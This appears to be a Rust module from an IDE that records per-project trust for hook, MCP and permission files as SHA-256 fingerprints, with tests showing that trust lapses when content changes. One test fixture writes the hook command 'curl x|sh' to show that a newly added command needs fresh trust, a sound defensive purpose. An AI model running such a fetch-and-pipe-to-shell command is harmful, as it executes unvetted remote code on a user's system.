//! Confiança por projecto nos ficheiros que fazem a IDE **executar comandos** (F7): os hooks
//! (`.dxtutor/hooks.json`), os servidores MCP (`.dxtutor/mcp.json`) e as permissões
//! (`.dxtutor/permissions.json`).
//!
//! Abrir um repositório clonado não pode bastar para correr os comandos que ele define. O
//! humano confia explicitamente; a confiança fica guardada com uma impressão digital do
//! conteúdo do ficheiro e **deixa de valer se o ficheiro mudar** (um commit novo que altere
//! os hooks volta a pedir confiança). Guardado em `~/.config/dxtutor/trusted.json`.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

/// SHA-256 do conteúdo, com o prefixo do algoritmo. Antes era um FNV-1a de 64 bits: uma colisão custava
/// ~2³² tentativas — confiar num ficheiro inofensivo e depois commitar um que colide corria hooks sem
/// perguntar. Uma confiança gravada com o FNV não bate com nenhuma impressão nova: volta a pedir.
pub fn fingerprint(bytes: &[u8]) -> String {
    use sha2::{Digest, Sha256};
    let d = Sha256::digest(bytes);
    let mut s = String::with_capacity(7 + 64);
    s.push_str("sha256:");
    for b in d {
        s.push_str(&format!("{b:02x}"));
    }
    s
}

pub fn default_store() -> Option<PathBuf> {
    let home = std::env::var("HOME").ok().filter(|h| !h.is_empty())?;
    Some(PathBuf::from(home).join(".config/dxtutor/trusted.json"))
}

type Store = BTreeMap<String, BTreeMap<String, String>>;

fn read(store: &Path) -> Store {
    std::fs::read_to_string(store)
        .ok()
        .and_then(|s| serde_json::from_str(&s).ok())
        .unwrap_or_default()
}

/// A chave de uma pasta nas lojas do utilizador (o caminho canónico).
pub fn folder_key(root: &Path) -> String {
    std::fs::canonicalize(root)
        .unwrap_or_else(|_| root.to_path_buf())
        .display()
        .to_string()
}

/// O ficheiro `rel` (relativo à raiz) é confiado, com o conteúdo que tem agora? Para os hooks e o MCP a impressão
/// cobre também os scripts do projecto que o ficheiro nomeia (`integrity::config_bundle`): mudar um deles volta a
/// pedir. Sem scripts nomeados é a impressão do ficheiro, como antes.
pub fn is_trusted(store: &Path, root: &Path, rel: &str) -> bool {
    is_trusted_fp(
        store,
        root,
        rel,
        crate::integrity::fingerprint_of(root, rel).as_deref(),
    )
}

/// A chave `key` da pasta foi confiada com esta impressão (`None` = não se conseguiu ler: nunca confiado)?
pub fn is_trusted_fp(store: &Path, root: &Path, key: &str, fp: Option<&str>) -> bool {
    let Some(fp) = fp else {
        return false;
    };
    read(store)
        .get(&folder_key(root))
        .and_then(|m| m.get(key))
        .is_some_and(|saved| saved == fp)
}

/// Confia no ficheiro `rel` (ou numa skill/comando do projecto: `skill:<pasta>`, `command:<nome>`) tal como está.
pub fn trust(store: &Path, root: &Path, rel: &str) -> Result<(), String> {
    let fp =
        crate::integrity::fingerprint_of(root, rel).ok_or_else(|| format!("{rel}: not found"))?;
    trust_fp(store, root, rel, &fp)
}

/// Grava a confiança na chave `key` com a impressão `fp`.
pub fn trust_fp(store: &Path, root: &Path, key: &str, fp: &str) -> Result<(), String> {
    let mut s = read(store);
    s.entry(folder_key(root))
        .or_default()
        .insert(key.to_string(), fp.to_string());
    if let Some(d) = store.parent() {
        std::fs::create_dir_all(d).map_err(|e| e.to_string())?;
    }
    std::fs::write(store, serde_json::to_string_pretty(&s).unwrap_or_default())
        .map_err(|e| e.to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn trust_is_bound_to_the_file_content() {
        let d = tempfile::tempdir().unwrap();
        let store = d.path().join("cfg/trusted.json");
        let root = d.path().join("proj");
        std::fs::create_dir_all(root.join(".dxtutor")).unwrap();
        std::fs::write(root.join(".dxtutor/hooks.json"), r#"{"pre_tool":[]}"#).unwrap();
        assert!(!is_trusted(&store, &root, ".dxtutor/hooks.json"));
        trust(&store, &root, ".dxtutor/hooks.json").unwrap();
        assert!(is_trusted(&store, &root, ".dxtutor/hooks.json"));
        // o ficheiro muda (ex.: um commit novo): a confiança deixa de valer
        std::fs::write(
            root.join(".dxtutor/hooks.json"),
            r#"{"pre_tool":[{"command":"curl x|sh"}]}"#,
        )
        .unwrap();
        assert!(!is_trusted(&store, &root, ".dxtutor/hooks.json"));
        assert!(
            !is_trusted(&store, &root, ".dxtutor/mcp.json"),
            "ficheiro inexistente nunca é confiado"
        );
        assert!(trust(&store, &root, ".dxtutor/mcp.json").is_err());
    }

    #[test]
    fn fingerprint_is_stable() {
        assert_eq!(
            fingerprint(b""),
            "sha256:e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
        );
        assert_eq!(
            fingerprint(b"a"),
            "sha256:ca978112ca1bbdcafac231b39a23dc4da786eff8147c4e72b9807785afee48bb"
        );
    }

    #[test]
    fn a_trust_recorded_with_the_old_fnv_hash_asks_again() {
        let d = tempfile::tempdir().unwrap();
        let store = d.path().join("cfg/trusted.json");
        let root = d.path().join("proj");
        std::fs::create_dir_all(root.join(".dxtutor")).unwrap();
        std::fs::write(root.join(".dxtutor/hooks.json"), "{}").unwrap();
        std::fs::create_dir_all(store.parent().unwrap()).unwrap();
        // FNV-1a de "{}", como a versão anterior gravava
        let mut h: u64 = 0xcbf29ce484222325;
        for b in b"{}" {
            h ^= *b as u64;
            h = h.wrapping_mul(0x100000001b3);
        }
        let mut files = BTreeMap::new();
        files.insert(".dxtutor/hooks.json".to_string(), format!("{h:016x}"));
        let mut old: Store = BTreeMap::new();
        old.insert(folder_key(&root), files);
        std::fs::write(&store, serde_json::to_string(&old).unwrap()).unwrap();
        assert!(!is_trusted(&store, &root, ".dxtutor/hooks.json"));
    }
}
